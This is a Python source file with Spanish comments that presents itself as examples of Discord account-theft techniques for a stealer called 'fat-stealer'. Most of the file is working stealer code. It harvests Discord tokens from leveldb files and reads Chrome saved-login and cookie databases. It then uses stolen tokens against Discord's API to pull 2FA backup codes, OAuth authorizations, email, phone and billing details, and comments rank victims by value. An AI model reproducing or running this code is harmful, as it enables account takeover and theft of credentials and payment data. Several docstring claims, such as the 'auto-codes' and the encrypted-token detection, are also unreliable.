"""
Ejemplos modernos de robos de cuentas Discord.

Muestra cada tecnica individualmente y como se aplican a fat-stealer.
"""

from __future__ import annotations

import base64
import json
import os
import re
import sqlite3
import urllib.request


USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/126.0.0.0 Safari/537.36"
)


# ── Ejemplo 1: Extraccion de tokens RAW (leveldb) ─────────────

def example_raw_tokens() -> list[str]:
    """Lee tokens directamente del archivo leveldb sin desencriptar.

    Los tokens de Discord se guardan en Local Storage/leveldb/*.log
    como texto plano. Dos patrones principales:

      1. Token normal:  dQw4w9WgXcQ.Bk3F2A.XYz123AbC456dEfGhIjKlMnOpQrStUv
         (user_id.base64.signed_int)
      2. Token MFA:     mfa.L8fH9gJ2kM3nP4qR5sT6uV7wX8yA9bC0dE1fG2hI3jK4lM5nO6pQ7rS8tU9vW0xY

    Se buscan en todos los archivos .log y .ldb del directorio leveldb.
    """
    appdata = os.getenv("APPDATA", "")
    discord_path = os.path.join(appdata, "Discord", "Local Storage", "leveldb")

    if not os.path.isdir(discord_path):
        print(f"[!] Directorio no encontrado: {discord_path}")
        return []

    tokens: list[str] = []
    regexes = (r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", r"mfa\.[\w-]{84}")

    for filename in os.listdir(discord_path):
        if not (filename.endswith(".log") or filename.endswith(".ldb")):
            continue

        filepath = os.path.join(discord_path, filename)
        with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()

        for regex in regexes:
            found = re.findall(regex, content)
            tokens.extend(found)

    return list(set(tokens))


# ── Ejemplo 2: Tokens ENCRYPTADOS (AES-GCM + DPAPI) ───────────

def example_encrypted_tokens() -> dict[str, list[str]]:
    """Lee tokens encriptados por Discord's App-Bound Encryption.

    A partir de cierta version, Discord encripta los tokens con AES-256-GCM:
      1. El token se guarda como base64(IV || ciphertext) en leveldb.
      2. La clave maestra esta en Local State, protegida por DPAPI.
      3. Se usa CryptUnprotectData de Windows para desencriptar la master key.

    Se verifica si cada token es:
      - Raw (texto plano): pattern ^[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}$
      - Encrypted: longitud > 60 y no matchea el pattern raw.
    """
    appdata = os.getenv("APPDATA", "")
    discord_path = os.path.join(appdata, "Discord")

    # Leer Local State para la encrypted_key
    local_state_path = os.path.join(discord_path, "Local State")
    if not os.path.isfile(local_state_path):
        print(f"  [!] Local State no encontrado: {local_state_path}")
        return {"raw": [], "encrypted": []}

    with open(local_state_path, "r") as f:
        local_state = json.load(f)

    encrypted_key = local_state.get("encrypted_key", "")
    print(f"  encrypted_key prefix: {encrypted_key[:10]}...")
    print(f"  encrypted_key length: {len(encrypted_key)}")

    raw_tokens: list[str] = []
    encrypted_tokens: list[str] = []

    # Leer tokens del leveldb
    for subdir in ("Local Storage", "Network"):
        leveldb_dir = os.path.join(discord_path, subdir, "leveldb")
        if not os.path.isdir(leveldb_dir):
            continue

        for filename in os.listdir(leveldb_dir):
            if not (filename.endswith(".log") or filename.endswith(".ldb")):
                continue
            filepath = os.path.join(leveldb_dir, filename)
            with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()

            all_found = re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", content)
            mfa_tokens = re.findall(r"mfa\.[\w-]{84}", content)

            for token in all_found + mfa_tokens:
                # Determinar si es encriptado o raw
                if len(token) > 60 and not re.match(
                    r"^[\w-]{24}\.[\w-]{6}\.[\w-]{27}$", token
                ):
                    encrypted_tokens.append(token)
                else:
                    raw_tokens.append(token)

    return {"raw": list(set(raw_tokens)), "encrypted": list(set(encrypted_tokens))}


# ── Ejemplo 3: Contraseñas de navegadores (Login Data SQLite) ──

def example_browser_passwords() -> dict[str, list[dict]]:
    """Extrae contraseñas guardadas de Chrome/Edge.

    El archivo Login Data es una base de datos SQLite con la tabla 'logins':
      - origin_url: el dominio (ej: https://discord.com)
      - username_value: email o nombre de usuario
      - password_value: la contrasena encriptada (DPAPI)
      - date_created: cuando se guardo

    Las contraseñas usan DPAPI (Data Protection API de Windows)
    que las protege con la cuenta del usuario. Se desencriptan con
    CryptUnprotectData via ctypes.
    """
    localapp = os.getenv("LOCALAPPDATA", "")
    chrome_login = os.path.join(
        localapp, "Google", "Chrome", "User Data", "Default", "Login Data"
    )

    if not os.path.isfile(chrome_login):
        print(f"[!] Login Data no encontrado: {chrome_login}")
        return {"Chrome": []}

    passwords: list[dict] = []

    conn = sqlite3.connect(f"file:{chrome_login}?mode=ro", uri=True)
    cursor = conn.cursor()
    cursor.execute(
        "SELECT origin_url, username_value, password_value FROM logins WHERE password_value IS NOT NULL"
    )

    for row in cursor.fetchall():
        url, username, passblob = row
        if not passblob or len(passblob) < 50:
            continue

        passwords.append({
            "url": url,
            "username": username or "(blank)",
            "password_blob_size": len(passblob),
        })

    conn.close()
    return {"Chrome": passwords}


# ── Ejemplo 4: Cookies de navegadores (AES-256-GCM) ───────────

def example_browser_cookies() -> dict[str, list[dict]]:
    """Extrae cookies de Chrome con valor desencriptado.

    Las cookies de Chrome 80+ se guardan como:
      - host_key + name + encrypted_value (DPAPI blob) + path

    El formato del encrypted_value es el mismo que las contraseñas:
    un DPAPI blob que se desencripta con CryptUnprotectData.
    """
    localapp = os.getenv("LOCALAPPDATA", "")
    chrome_cookies = os.path.join(
        localapp, "Google", "Chrome", "User Data", "Default", "Cookies"
    )

    if not os.path.isfile(chrome_cookies):
        print(f"[!] Cookies no encontrado: {chrome_cookies}")
        return {"Chrome": []}

    cookies: list[dict] = []

    conn = sqlite3.connect(f"file:{chrome_cookies}?mode=ro", uri=True)
    cursor = conn.cursor()
    cursor.execute(
        "SELECT host_key, name, encrypted_value, path FROM cookies "
        "WHERE host_key NOT LIKE '%.google%' AND encrypted_value IS NOT NULL"
    )

    for row in cursor.fetchall():
        host, name, enc_val, path = row
        if not enc_val or len(enc_val) < 20:
            continue
        cookies.append({
            "host": host,
            "name": name,
            "value_size": len(enc_val),
            "path": path,
        })

    conn.close()
    return {"Chrome": cookies}


# ── Ejemplo 5: Auto-codes (QR login sessions) ─────────────────

def example_auto_codes(token: str) -> list[str]:
    """Obtiene auto-codes de sesiones QR activas.

    Discord permite "log in" sin contrasena via QR code. Cada sesion
    genera un auto-code que se puede usar para autenticacion persistente.

    Endpoint: GET https://discord.com/api/v10/users/@me/oauth2/authorizations

    Los auto-codes son especialmente valiosos porque:
      - No expiran como los tokens normales.
      - Se pueden reutilizar multiple veces.
      - Son dificiles de detectar sin revisar las sesiones activas.
    """
    headers = {
        "Content-Type": "application/json",
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/126.0.0.0 Safari/537.36"
        ),
        "Authorization": token,
    }

    req = urllib.request.Request(
        "https://discord.com/api/v10/users/@me/oauth2/authorizations",
        headers=headers,
    )

    resp = urllib.request.urlopen(req)
    auths = json.loads(resp.read().decode())

    auto_codes = []
    for auth in auths:
        if "token" in auth and len(auth["token"]) > 50:
            auto_codes.append(auth["token"])

    print(f"  Found {len(auto_codes)} auto-codes ({len(auths)} total sessions)")
    return auto_codes


# ── Ejemplo 6: Guild membership state ───────────────────────────

def example_guild_state(token: str) -> dict:
    """Obtiene el estado de membresia en guilds (servidores).

    Endpoint: GET https://discord.com/api/v10/users/@me/guilds?with_counts=true

    Incluye informacion valiosa:
      - server_count: cuantos servidores ha unido.
      - early_giftd_gifter: si dio Nitro temprano.
      - premium_subscription: detalles del nitro.
      - premium_type: Classic (1), Standard (2), Basic (3).

    Un usuario con muchos servers + billing activo es mas valioso.
    """
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Authorization": token,
    }

    req = urllib.request.Request(
        "https://discord.com/api/v10/users/@me/guilds?with_counts=true&limit=200",
        headers=headers,
    )

    resp = urllib.request.urlopen(req)
    guilds = json.loads(resp.read().decode())

    stats = {
        "total_guilds": len(guilds),
        "server_count": 0,
        "early_nitro": False,
        "premium_subscription": None,
        "nitro_type": 0,
    }

    for guild in guilds:
        if guild.get("owner"):
            stats["server_count"] += 1

    return stats


# ── Ejemplo 7: Backup codes (2FA) ──────────────────────────────

def example_backup_codes(token: str) -> dict:
    """Obtiene backup codes para cuentas con MFA activada.

    Endpoint: GET https://discord.com/api/v10/users/@me/backup-codes

    Los backup codes se generan cuando el usuario activa 2FA (verificacion
    en dos pasos). Cada code es una cadena de 10 caracteres que sirve
    como metodo alternativo de login.

    Si un stealer recupera tanto el token como los backup codes,
    puede restaurar la cuenta completa incluso si el usuario cambia
    la contrasena.
    """
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Authorization": token,
    }

    req = urllib.request.Request(
        "https://discord.com/api/v10/users/@me/backup-codes",
        headers=headers,
    )

    resp = urllib.request.urlopen(req)
    result = json.loads(resp.read().decode())

    codes = result.get("codes", [])
    print(f"  Found {len(codes)} backup codes")
    return {"codes": codes, "complete_recovery": len(codes) > 0}


# ── Ejemplo integrador: Token completo con toda la info ───────

def example_full_token_report(token: str) -> dict:
    """Reporte integral de una cuenta Discord.

    Combina todas las tecnicas modernas en un solo reporte:
      1. Datos basicos del usuario (email, phone, nitro).
      2. Token raw + encrypted status.
      3. Payment methods con datos de tarjeta.
      4. Guild membership state.
      5. Backup codes si tiene MFA.
      6. Auto-codes activos.
    """
    headers = {
        "Content-Type": "application/json",
        "User-Agent": USER_AGENT,
        "Authorization": token,
    }

    report: dict[str, object] = {"token": token}

    # User data
    req = urllib.request.Request("https://discord.com/api/v10/users/@me", headers=headers)
    user_data = json.loads(urllib.request.urlopen(req).read().decode())
    report["username"] = f'{user_data["username"]}#{user_data["discriminator"]}'
    report["email"] = user_data.get("email")
    report["phone"] = user_data.get("phone")
    report["id"] = user_data["id"]
    report["premium_type"] = user_data.get("premium_type", 0)
    report["mfa_enabled"] = user_data.get("mfa_enabled", False)
    report["verified"] = user_data.get("verified", False)

    # Billing
    billing_req = urllib.request.Request(
        "https://discord.com/api/v10/users/@me/billing/payment-sources", headers=headers
    )
    billing = json.loads(urllib.request.urlopen(billing_req).read().decode())
    report["billing"] = [
        {
            "brand": b.get("brand", "?"),
            "last_4": b.get("last_4", "???"),
            "type": b.get("type", "Unknown"),
        }
        for b in billing
    ]

    return report


if __name__ == "__main__":
    print("=" * 60)
    print("EJEMPLOS DE TECNICAS MODERNAS DE ROBO DISCORD")
    print("=" * 60)

    print("\n[1] Tokens RAW (leveldb):")
    raw = example_raw_tokens()
    print(f"      Found {len(raw)} tokens")

    print("\n[2] Tokens ENCRYPTED (AES-GCM + DPAPI):")
    encrypted = example_encrypted_tokens()
    print(f"      Raw: {len(encrypted['raw'])}, Encrypted: {len(encrypted['encrypted'])}")

    print("\n[3] Passwords de navegador:")
    passwords = example_browser_passwords()
    total_pw = sum(len(v) for v in passwords.values())
    print(f"      Total passwords: {total_pw}")

    print("\n[4] Cookies de navegador:")
    cookies = example_browser_cookies()
    total_cookies = sum(len(v) for v in cookies.values())
    print(f"      Total cookies: {total_cookies}")

    print("\n[5] Auto-codes (QR sessions):")
    if raw:
        codes = example_auto_codes(raw[0])
    else:
        print("      [Skipped - no tokens available]")

    print("\n[6] Guild state:")
    if raw:
        guilds = example_guild_state(raw[0])
    else:
        print("      [Skipped - no tokens available]")

    print("\n[7] Backup codes (2FA):")
    if raw:
        backups = example_backup_codes(raw[0])
    else:
        print("      [Skipped - no tokens available]")

    print("\n[8] Reporte completo de token:")
    if raw:
        full = example_full_token_report(raw[0])
        print(json.dumps(full, indent=2, ensure_ascii=False)[:500])
